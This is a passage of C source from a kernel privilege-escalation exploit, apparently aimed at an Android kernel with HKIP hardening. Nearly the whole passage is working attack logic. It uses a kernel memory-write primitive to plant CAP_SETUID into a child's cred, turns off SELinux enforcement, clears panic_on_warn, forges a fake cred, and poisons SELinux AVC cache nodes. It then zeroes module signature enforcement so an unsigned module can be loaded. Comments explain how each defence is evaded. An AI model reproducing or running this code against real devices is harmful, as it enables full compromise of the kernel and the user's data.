    logf("[+] child=%d cred=%#llx target(euid)=%#llx\n", C, R, R + CRED_EUID_OFF);
    if (leak_only)
    {
        close(go_fd);
        close(st_fd);
        kill(C, SIGKILL);
        waitpid(C, NULL, 0);
        logf("[+] leak-only run complete\n");
        return 0;
    }
    if (ensure_pool() != 0)
        return 1;
    ensure_raw();

    if (!g_fake_stage)
    {
        struct plant_res r;
        memset(&r, 0, sizeof(r));
        /*
         * Give the child CAP_SETUID via cred->cap_effective only.  HKIP's
         * "root-looking cred" checks (hkip_check_uid_root in capable()/
         * prepare_creds, and the inlined check in cap_vm_enough_memory)
         * test uid/euid/suid, cap_inheritable, cap_permitted and fsuid
         * (plus the gid side), but NOT cap_effective.  A mode-2 plant writes
         * the 8-byte pointer A (=V+TIMER_IT_OFF) to target, so cred+
         * CRED_CAP_EFF_OFF becomes A.  A's low byte is (0x88 + 0x28*k) & 0xff
         * for timer slab slot k, so retry until bit 7 (CAP_SETUID) is set.
         * The child then calls setuid(0): prepare_creds() sees a non-root-
         * looking cred (passes), and commit_creds() -> hkip_update_xid_root()
         * sets the pid's hkip_uid_root_bits bit through hvc -- the sanctioned
         * path, unlike our own direct write to that HKIP-protected bitmap
         * (which EL3 flags as an attack event and reverts).
         */
        for (int a = 0; a < 24 && !(r.ok && (r.A & 0x80)); a++)
        {
            memset(&r, 0, sizeof(r));
            logf("[+] cap_eff plant attempt %d/24\n", a + 1);
            run_plant(R + CRED_CAP_EFF_OFF, 1, 2, &r, raw);
            if (r.ok)
                logf("[+] cap_eff plant A=%#llx bit7=%d\n",
                     r.A, (int)((r.A >> 7) & 1));
        }
        if (!(r.ok && (r.A & 0x80)))
            park_forever("no usable cap_effective plant");

        /*
         * SELinux's shell domain has no capability rules at all (no
         * "allow shell ... capability" in the plat/system_ext/vendor CIL),
         * so selinux_capable() would still deny CAP_SETUID.  Flip
         * selinux_state.enforcing (byte 0) to 0 with a zero plant: the
         * 8-byte store at selinux_state-7 covers it.
         * (modtest handles this via avc poisoning instead.)
         */
        if (!g_modtest)
        {
            struct plant_res r3;

            memset(&r3, 0, sizeof(r3));
            for (int a = 0; a < 6 && !r3.ok; a++)
            {
                logf("[+] selinux plant attempt %d/6\n", a + 1);
                run_plant(SELINUX_STATE_STATIC + g_slide - 7, 1, 0, &r3, raw);
            }
            if (!r3.ok)
                park_forever("no successful selinux plant");
        }
    }
    else
    {
        struct plant_res fc;

        if (!g_child_task)
            park_forever("child task not leaked");
        memset(&fc, 0, sizeof(fc));
        /*
         * The self-parent erase takes the RB_EMPTY_NODE WARN; the target
         * kernel keeps panic_on_warn at 0.  The sysctl is only readable after
         * SELinux is off, so the WARN cannot be gated before this plant.
         *
         * Point task->cred at the reclaimed page.  The fake cred starts at
         * the stale node address; rb_erase dirties uid/gid with the target,
         * so one zero write repairs them.  suid/sgid keep the rb_left
         * target; the fake cred's full CAP_SETUID and euid 0 make that
         * irrelevant for the fork/exec handoff.
         */
        if (stage_write(g_child_task + OFF_TASK_CRED, 2, "fake_cred",
                        raw, &fc))
            park_forever("fake cred write failed");
        if (!g_slide)
            park_forever("no KASLR slide");
        logf("[+] fake cred A=%#llx selinux_state=%#llx\n", fc.A,
             SELINUX_STATE_STATIC + g_slide);
        if (stage_write(SELINUX_STATE_STATIC + g_slide - 7, 0,
                        "selinux", raw, NULL))
            park_forever("selinux write failed");
        if (read_panic_on_warn() != 0 &&
            stage_write(PANIC_ON_WARN_STATIC + g_slide, 0,
                        "panic_on_warn", raw, NULL))
            park_forever("panic_on_warn write failed");
        if (stage_write(fc.A + CRED_UID_OFF, 0, "fake_uid", raw, NULL))
            park_forever("fake uid fix failed");
        if (CRED_UID_OFF == 4 &&
            stage_write(fc.A + 0x14, 0, "fake_euid", raw, NULL))
            park_forever("fake euid fix failed");
    }
    logf("[+] cred writes landed, waking child\n");

    trace_start(); /* clear the per-cpu ring so only the child's events remain */

    if (write(go_fd, "A", 1) != 1)
        logf("[!] child wake write failed\n");

    if (g_modtest)
    {
        int st = 0;

        modtest_orchestrate(R, C, raw, go_fd, st_fd);
        close(go_fd);
        close(st_fd);
        if (waitpid(C, &st, 0) == C)
            logf("[+] child exit status=%#x\n", st);
        logf("[+] done\n");
        return 0;
    }

    {
        struct child_report rep;
        struct pollfd pf = {.fd = st_fd, .events = POLLIN};
        ssize_t rn = -1;
        int need_poison = 0;

        if (poll(&pf, 1, 10000) > 0)
            rn = read(st_fd, &rep, sizeof(rep));
        if (rn == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC)
        {
            logf("[+] child report uid=%d euid=%d setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
                 rep.uid, rep.euid, rep.setuid_ret, rep.setuid_errno,
                 rep.ruid, rep.reuid, rep.rsuid);
            if (rep.setuid_ret != 0 || rep.reuid != 0)
                need_poison = 1;
        }
        else
        {
            logf("[!] child report missing (n=%zd)\n", rn);
        }

        if (need_poison)
        {
            /*
             * modtest also needs CAP_SYS_MODULE (bit 16) in the same
             * (sid,sid,capability) avc node that lets setuid(0) through.
             */
            if (g_modtest)
                g_poison_mask = 0x10080u;
            for (int rd = 0; rd < 5 && rep.euid != 0; rd++)
            {
                unsigned long long node = 0;
                struct plant_res r4;
                int ok = 0;

                node = find_avc_node(raw, (int)C);
                logf("[+] avc poison round=%d node=%#llx\n", rd + 1, node);
                memset(&r4, 0, sizeof(r4));
                if (node)
                {
                    g_poison_node = node;
                    for (int a = 0; a < 6; a++)
                    {
                        memset(&r4, 0, sizeof(r4));
                        logf("[+] avc poison plant attempt %d/6\n", a + 1);
                        run_plant(0, 1, 4, &r4, raw);
                        if (r4.ok)
                        {
                            ok = 1;
                            logf("[+] avc poison ok A=%#llx target=%#llx\n",
                                 r4.A, g_poison_target);
                            break;
                        }
                    }
                }
                if (!ok)
                {
                    logf("[!] avc poison failed round=%d; child left waiting\n",
                         rd + 1);
                    break;
                }
                trace_start();
                if (write(go_fd, "B", 1) != 1)
                {
                    logf("[!] child retry wake write failed\n");
                    break;
                }
                pf.events = POLLIN;
                rn = -1;
                if (poll(&pf, 1, 10000) > 0)
                    rn = read(st_fd, &rep, sizeof(rep));
                if (rn == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC)
                    logf("[+] child report r=%d uid=%d euid=%d setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
                         rd + 1, rep.uid, rep.euid, rep.setuid_ret, rep.setuid_errno,
                         rep.ruid, rep.reuid, rep.rsuid);
                else
                    logf("[!] child report missing r=%d (n=%zd)\n", rd + 1, rn);
            }
        }

        if (g_modtest && rep.euid == 0)
        {
            unsigned long long nc;
            struct plant_res rb, rs;
            int okay = 1;

            /*
             * The setuid(0) commit allocated a fresh cred; find it in the
             * ring (last cred_jar alloc by the child) and give it
             * cap_effective = A with CAP_SYS_MODULE (bit 16).  The child
             * stays in this process (no exec: cap_bprm_creds_from_file does
             * not hand euid-0 exec the bset on this kernel), so
             * cap_capable() in init_module's capable() check sees bit 16.
             */
            nc = find_last_cred_alloc(raw, (int)C);
            logf("[+] modtest newcred=%#llx\n", nc);
            if (!is_kernel_ptr(nc))
            {
                logf("[-] modtest: no new cred found in trace\n");
                okay = 0;
            }
            memset(&rb, 0, sizeof(rb));
            for (int a = 0; okay && a < 10 && !(rb.ok && (rb.A & (1ULL << 16))); a++)
            {
                memset(&rb, 0, sizeof(rb));
                logf("[+] cap_eff plant attempt %d/10\n", a + 1);
                run_plant(nc + CRED_CAP_EFF_OFF, 1, 2, &rb, raw);
                if (rb.ok)
                    logf("[+] cap_eff plant A=%#llx bit16=%d\n",
                         rb.A, (int)((rb.A >> 16) & 1));
            }
            if (okay && !(rb.ok && (rb.A & (1ULL << 16))))
            {
                logf("[-] cap_eff plant failed\n");
                okay = 0;
            }
            memset(&rs, 0, sizeof(rs));
            for (int a = 0; okay && a < 6 && !rs.ok; a++)
            {
                logf("[+] sig_enforce plant attempt %d/6\n", a + 1);
                run_plant(SIG_ENFORCE_STATIC + g_slide, 1, 0, &rs, raw);
            }
            if (okay && !rs.ok)
            {
                logf("[-] sig_enforce plant failed\n");
                okay = 0;
            }

            if (okay)
            {
                logf("[+] modtest: cap_eff=%#llx sig_enforce zeroed; release child\n",
                     rb.A);
                trace_start();
                if (write(go_fd, "C", 1) != 1)
                    logf("[!] modtest child release failed\n");

                for (int rd = 0; rd < 12; rd++)
                {
                    pf.events = POLLIN;
                    rn = -1;
                    if (poll(&pf, 1, 20000) > 0)
                        rn = read(st_fd, &rep, sizeof(rep));
                    if (rn != (ssize_t)sizeof(rep) || rep.magic != CHILD_MAGIC)
                    {
                        logf("[!] modtest report missing rd=%d (n=%zd)\n", rd, rn);
                        break;
                    }
                    if (rep.setuid_ret == -7777)
                    {
                        logf("[+] modtest ready round=%d\n", rep.ruid);
                        trace_start();
                        if (write(go_fd, "C", 1) != 1)
                        {
                            logf("[!] modtest ready wake failed\n");
                            break;
                        }
                        continue;
                    }
                    logf("[+] modtest result round=%d rc=%d errno=%d uid=%d euid=%d\n",
                         rep.ruid, rep.setuid_ret, rep.setuid_errno,
                         rep.uid, rep.euid);
                    if (rep.setuid_ret == 0)
                    {
                        logf("[+] modtest: init_module returned 0 (module loaded)\n");
                        break;
                    }
                    {
                        unsigned long long nodes[8];
                        int nn = find_avc_nodes(raw, (int)C, nodes, 8);
                        int poisoned = 0;

                        logf("[+] modtest avc nodes n=%d first=%#llx\n", nn,
                             nn > 0 ? nodes[0] : 0ULL);
                        /* module_load (system, bit5) | CAP_SYS_MODULE (cap, bit16) */
                        g_poison_mask = 0x10020u;
                        for (int k = 0; k < nn && k < 4; k++)
                        {
                            struct plant_res r4;
                            int okp = 0;

                            g_poison_node = nodes[k];
                            for (int a = 0; a < 5 && !okp; a++)
                            {
                                memset(&r4, 0, sizeof(r4));
                                logf("[+] modtest avc poison node=%#llx try=%d\n",
                                     nodes[k], a + 1);
                                run_plant(0, 1, 4, &r4, raw);
                                if (r4.ok)
                                {
                                    okp = 1;
                                    poisoned = 1;
                                    logf("[+] modtest poison ok node=%#llx A=%#llx target=%#llx\n",
                                         nodes[k], r4.A, g_poison_target);
                                }
                            }
                        }
                        if (!poisoned)
                        {
                            logf("[-] modtest: no avc node poisoned; child left waiting\n");
                            break;
                        }
                    }
                    trace_start();
                    if (write(go_fd, "C", 1) != 1)
                    {
                        logf("[!] modtest retry wake failed\n");
                        break;
                    }
                }
            }
        }
        close(go_fd);
        close(st_fd);
    }

    {
        int st = 0;

        if (waitpid(C, &st, 0) == C)
            logf("[+] child exit status=%#x\n", st);
    }
    if (g_fake_stage)
        hold_forever();
    if (g_held)
        park_forever("root shell finished; failed-plant zombies are held");
    logf("[+] done\n");
    return 0;
}
